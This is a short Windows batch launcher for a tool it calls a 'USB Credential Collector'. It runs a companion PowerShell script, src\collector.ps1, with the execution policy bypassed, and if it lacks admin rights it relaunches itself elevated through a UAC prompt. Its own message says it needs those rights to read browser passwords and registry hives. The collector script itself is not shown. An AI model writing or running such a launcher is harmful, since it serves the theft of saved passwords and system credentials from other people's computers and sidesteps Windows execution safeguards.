@echo off
chcp 65001 >nul
title USB Credential Collector
set "SCRIPT=%~dp0src\collector.ps1"
if not exist "%SCRIPT%" (
  echo File not found: %SCRIPT%
  pause
  exit /b 1
)
net session >nul 2>&1
if %errorlevel%==0 (
  powershell.exe -NoProfile -ExecutionPolicy Bypass -File "%SCRIPT%"
) else (
  echo Administrator rights are needed to read browser passwords and registry hives.
  echo Accept the UAC prompt...
  powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "Start-Process -FilePath 'powershell.exe' -Verb RunAs -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-NoExit','-File','\"%SCRIPT%\"'"
)
